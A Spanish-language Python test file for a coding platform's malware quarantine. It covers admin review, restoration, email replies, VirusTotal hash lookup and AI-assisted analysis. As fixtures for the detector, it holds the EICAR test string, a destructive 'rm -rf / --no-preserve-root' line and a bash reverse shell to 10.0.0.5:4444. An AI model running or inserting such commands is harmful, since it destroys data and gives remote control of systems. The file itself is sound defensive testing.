"""Cuarentena del escudo, conversación del aviso y restauración desde el panel del administrador."""
import email
import json
import os
import tempfile
import unittest
from unittest import mock

import utilidades
from app import create_app
from models import ArchivoPermitido, Incidente, MensajeIncidente, User, db
from flask import g

from servicios import correo_entrante
from servicios.admin import correo_admin

EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


class AvisosTest(unittest.TestCase):
    def setUp(self):
        utilidades._RATE_LIMITS.clear()
        os.environ["ADMIN_CLAVE"] = "ClaveAdmin-123"
        os.environ.pop("ADMIN_EMAIL", None)
        self.alm = tempfile.mkdtemp()
        self.app = create_app({"TESTING": True, "SECRET_KEY": "x", "SQLALCHEMY_DATABASE_URI": "sqlite://", "SESSION_COOKIE_SECURE": False,
                               "GOOGLE_CLIENT_ID": "", "GOOGLE_CLIENT_SECRET": "", "ALMACEN_ARCHIVOS": self.alm})
        self.ctx = self.app.app_context(); self.ctx.push(); db.create_all()
        self.u = self.cliente("ana@example.com")
        self.admin = self.cliente(correo_admin())
        g.pop("_login_user", None)
        self.assertEqual(self._g() or self.admin.post("/api/admin/entrar", json={"clave": "ClaveAdmin-123"}, headers=self.admin.h).status_code, 200)

    def tearDown(self):
        os.environ.pop("ADMIN_CLAVE", None)
        db.session.remove(); db.drop_all(); db.engine.dispose(); self.ctx.pop()

    def _g(self):
        g.pop("_login_user", None)

    def cliente(self, correo):
        g.pop("_login_user", None)
        c = self.app.test_client()
        c.get("/api/auth/me/")
        c.h = {"X-CSRFToken": c.get_cookie("csrftoken").value}
        c.post("/api/auth/register/", json={"nombre": "Ana", "email": correo, "password": "Clave123"}, headers=c.h)
        return c

    def guardar(self, files):
        g.pop("_login_user", None)
        return self._g() or self.u.put("/api/trabajo/", json={"files": files, "folders": [], "git": {}}, headers=self.u.h)

    def test_cuarentena_conversacion_y_restaurar(self):
        r = self.guardar({"main.py": "print(1)", "eicar.txt": EICAR}).get_json()
        self.assertEqual([b["ruta"] for b in r["bloqueados"]], ["eicar.txt"])
        iid = r["bloqueados"][0]["incidente"]
        inc = db.session.get(Incidente, iid)
        self.assertTrue(inc.cuarentena, "el archivo no se borra: queda en cuarentena")
        self.assertNotIn("eicar.txt", self._g() or self.u.get("/api/trabajo/").get_json()["proyecto"]["files"])
        # La persona escribe desde la ventana del detector
        self.assertEqual(self._g() or self.u.post(f"/api/avisos/{iid}/mensaje", json={"texto": "Es el archivo de prueba de la clase de seguridad"}, headers=self.u.h).status_code, 200)
        avisos = self._g() or self.u.get("/api/avisos").get_json()["avisos"]
        self.assertTrue(avisos[0]["en_cuarentena"])
        # El administrador lo ve, responde y lo restaura con «Ignorar»
        lista = self._g() or self.admin.get("/api/admin/incidentes").get_json()["incidentes"]
        self.assertEqual((lista[0]["sin_leer"], lista[0]["en_cuarentena"], lista[0]["archivo"]), (1, True, "eicar.txt"))
        m = self._g() or self.admin.get(f"/api/admin/incidentes/{iid}/mensajes").get_json()["mensajes"]
        self.assertEqual(m[0]["texto"], "Es el archivo de prueba de la clase de seguridad")
        self.assertEqual(self._g() or self.admin.post(f"/api/admin/incidentes/{iid}/mensajes", json={"texto": "Lo reviso"}, headers=self.admin.h).status_code, 200)
        r = self._g() or self.admin.post(f"/api/admin/incidentes/{iid}", json={"decision": "ignorar"}, headers=self.admin.h)
        self.assertEqual(r.status_code, 200, r.get_json())
        self.assertTrue(r.get_json()["incidente"]["restaurado"])
        self.assertEqual(self._g() or self.u.get("/api/trabajo/").get_json()["proyecto"]["files"].get("eicar.txt"), EICAR, "vuelve al proyecto")
        # Ya no se vuelve a bloquear
        self.assertEqual(self.guardar({"main.py": "print(1)", "eicar.txt": EICAR}).get_json()["bloqueados"], [])
        conv = self._g() or self.u.get("/api/avisos").get_json()["avisos"][0]["mensajes"]
        self.assertEqual([x["autor"] for x in conv], ["usuario", "admin", "admin"])
        self.assertIn("restauré", conv[-1]["texto"])
        # Otra persona no ve ni escribe en avisos ajenos
        otro = self.cliente("luis@example.com")
        self.assertEqual(self._g() or otro.post(f"/api/avisos/{iid}/mensaje", json={"texto": "hola hola"}, headers=otro.h).status_code, 404)
        self.assertEqual(self._g() or otro.get(f"/api/admin/incidentes/{iid}/mensajes").status_code, 404)

    def test_subida_bloqueada_queda_en_cuarentena_y_se_restaura(self):
        r = self._g() or self.u.post("/api/trabajo/archivos/?nombre=eicar.com", data=EICAR.encode(), headers={**self.u.h, "Content-Type": "application/octet-stream"})
        self.assertEqual(r.status_code, 422)
        iid = r.get_json()["incidente"]
        self.assertTrue(iid)
        r = self._g() or self.admin.post(f"/api/admin/incidentes/{iid}", json={"decision": "ignorar"}, headers=self.admin.h)
        self.assertEqual(r.status_code, 200, r.get_json())
        files = self._g() or self.u.get("/api/trabajo/").get_json()["proyecto"]["files"]
        self.assertTrue(files.get("restaurados/eicar.com", "").startswith("ccbin:v1:"))
        uid = db.session.get(Incidente, iid).usuario_id
        self.assertEqual(ArchivoPermitido.query.filter_by(usuario_id=uid).count(), 1)

    def test_respuesta_por_correo_llega_al_panel(self):
        self.guardar({"eicar.txt": EICAR})
        inc = Incidente.query.first()
        respuesta = email.message.EmailMessage()
        respuesta["Subject"] = f"Re: ⚠️ Infracción de seguridad en tu cuenta de CódigoCamp (Alta) [Aviso #{inc.id}]"
        respuesta["From"] = "Ana <ana@example.com>"
        respuesta.set_content("Fue un ejemplo del profe, ¡perdón!\n\nEl lun, 1 dic 2026 a las 10:00, CódigoCamp escribió:\n> Hola Ana…")
        falso = respuesta.as_bytes()
        suplantado = email.message.EmailMessage(); suplantado["Subject"] = f"Re: [Aviso #{inc.id}]"; suplantado["From"] = "otro@example.com"; suplantado.set_content("hola")

        class Imap:
            def __init__(s, *a, **k): s.marcados = []
            def __enter__(s): return s
            def __exit__(s, *a): return False
            def login(s, *a): pass
            def select(s, *a): pass
            def search(s, *a): return "OK", [b"1 2"]
            def fetch(s, n, *a): return "OK", [(b"x", falso if n == b"1" else suplantado.as_bytes())]
            def store(s, n, *a): s.marcados.append(n)
        self.app.config.update(MAIL_USER="codigocamp@gmail.com", MAIL_PASSWORD="clave")
        with mock.patch.object(correo_entrante.imaplib, "IMAP4_SSL", Imap):
            self.assertEqual(correo_entrante.revisar_buzon(self.app), 1, "solo la del dueño del aviso")
        m = MensajeIncidente.query.all()
        self.assertEqual((m[0].via, m[0].texto), ("correo", "Fue un ejemplo del profe, ¡perdón!"))


class AnalisisYAdjuntosTest(AvisosTest):
    def test_analisis_ayuda_a_decidir_y_virustotal_por_huella(self):
        r = self.guardar({"limpiar.sh": "echo hola\nrm -rf / --no-preserve-root\necho chao\n", "eicar.txt": EICAR}).get_json()
        ids = {b["ruta"]: b["incidente"] for b in r["bloqueados"]}
        self._g()
        a = self.admin.get(f"/api/admin/incidentes/{ids['eicar.txt']}/analisis").get_json()
        self.assertEqual(a["opinion"]["nivel"], "probable_falso", "EICAR es la prueba inofensiva estándar")
        self.assertEqual((a["virustotal"]["configurado"], a["virustotal"]["enlace"].endswith(a["sha256"])), (False, True))
        if "limpiar.sh" in ids:
            self._g()
            b = self.admin.get(f"/api/admin/incidentes/{ids['limpiar.sh']}/analisis").get_json()
            self.assertIn(2, [x["linea"] for x in b["por_linea"]], "marca la línea peligrosa")
            self.assertTrue(any(l["marcada"] for l in b["vista"]["lineas"]))
            self.assertTrue(any(c["clase"] == "comando" for c in b["cadenas"]))
        # Con clave de VirusTotal: solo se consulta la huella
        class Resp:
            def __enter__(s): return s
            def __exit__(s, *x): return False
            def read(s, *x): return json.dumps({"data": {"attributes": {"last_analysis_stats": {"malicious": 60, "undetected": 5},
                                                                          "last_analysis_results": {"X": {"category": "malicious", "result": "EICAR-Test-File"}}}}}).encode()
        with mock.patch.dict(os.environ, {"VIRUSTOTAL_API_KEY": "k"}), mock.patch("urllib.request.urlopen", return_value=Resp()) as ab:
            self._g()
            a = self.admin.get(f"/api/admin/incidentes/{ids['eicar.txt']}/analisis").get_json()
        self.assertEqual((a["virustotal"]["malicioso"], a["virustotal"]["nombres"]), (60, ["EICAR-Test-File"]))
        self.assertIn(f"/files/{a['sha256']}", ab.call_args[0][0].full_url)
        self._g()
        self.assertEqual(self.u.get(f"/api/admin/incidentes/{ids['eicar.txt']}/analisis").status_code, 404, "solo el admin")

    def test_imagenes_y_videos_de_apoyo(self):
        import io
        iid = self.guardar({"eicar.txt": EICAR}).get_json()["bloqueados"][0]["incidente"]
        png = b"\x89PNG\r\n\x1a\n" + b"\x00" * 100
        mp4 = b"\x00\x00\x00\x18ftypmp42" + b"\x00" * 100
        self._g()
        r = self.u.post(f"/api/avisos/{iid}/mensaje", data={"texto": "Mira la captura del enunciado", "adjuntos": [(io.BytesIO(png), "captura.png"), (io.BytesIO(mp4), "video.mp4")]},
                        headers=self.u.h, content_type="multipart/form-data")
        self.assertEqual(r.status_code, 200, r.get_json())
        adj = r.get_json()["aviso"]["mensajes"][-1]["adjuntos"]
        self.assertEqual([a["tipo"] for a in adj], ["image/png", "video/mp4"])
        self._g()
        self.assertEqual(self.u.get(adj[0]["url"]).data, png)
        self._g()
        self.assertEqual(self.admin.get(adj[1]["url"]).status_code, 200, "el admin también lo ve")
        otro = self.cliente("pepe@example.com")
        self._g()
        self.assertEqual(otro.get(adj[0]["url"]).status_code, 404, "nadie más")
        self._g()
        r = self.u.post(f"/api/avisos/{iid}/mensaje", data={"texto": "programa", "adjuntos": [(io.BytesIO(b"MZ\x90\x00" + b"\x00" * 64), "foto.png")]},
                        headers=self.u.h, content_type="multipart/form-data")
        self.assertEqual(r.status_code, 422, "un .exe disfrazado de foto no entra")
        self._g()
        m = self.admin.get(f"/api/admin/incidentes/{iid}/mensajes").get_json()["mensajes"]
        self.assertEqual(len(m[-1]["adjuntos"]), 2)


class OpinionIATest(AvisosTest):
    def test_la_ia_da_su_veredicto_y_senala_lineas(self):
        script = "echo 'instalando'\nbash -i >& /dev/tcp/10.0.0.5/4444 0>&1\necho listo\n"
        r = self.guardar({"instalar.sh": script}).get_json()
        self.assertTrue(r["bloqueados"], r)
        iid = r["bloqueados"][0]["incidente"]
        vistos = {}

        def falsa(prompt, sistema, **k):
            vistos["prompt"] = prompt
            return 'Claro: ```json\n{"veredicto": "virus", "confianza": 92, "resumen": "Abre una shell inversa", "partes": [{"linea": 2, "peligro": "alto", "por_que": "conecta a 10.0.0.5"}], "recomendacion": "Bloquear"}\n```'
        with mock.patch("rutas.tutor._texto_gemini", side_effect=falsa):
            self._g()
            o = self.admin.post(f"/api/admin/incidentes/{iid}/analisis/ia", json={}, headers=self.admin.h).get_json()
        self.assertEqual((o["veredicto"], o["confianza"], o["partes"][0]["linea"]), ("virus", 92, 2))
        self.assertIn("2 | bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", vistos["prompt"], "la IA ve el archivo con números de línea")
        self.assertIn("<<<ARCHIVO>>>", vistos["prompt"])
        with mock.patch("rutas.tutor._texto_gemini", return_value="no sé"):
            self._g()
            o = self.admin.post(f"/api/admin/incidentes/{iid}/analisis/ia", json={}, headers=self.admin.h).get_json()
        self.assertEqual(o["veredicto"], "dudoso", "si la IA no responde en JSON, queda como dudoso")
        self._g()
        a = self.admin.get(f"/api/admin/incidentes/{iid}/analisis?vt=0").get_json()
        self.assertEqual(len(a["vista"]["lineas"]), 3, "el archivo completo")
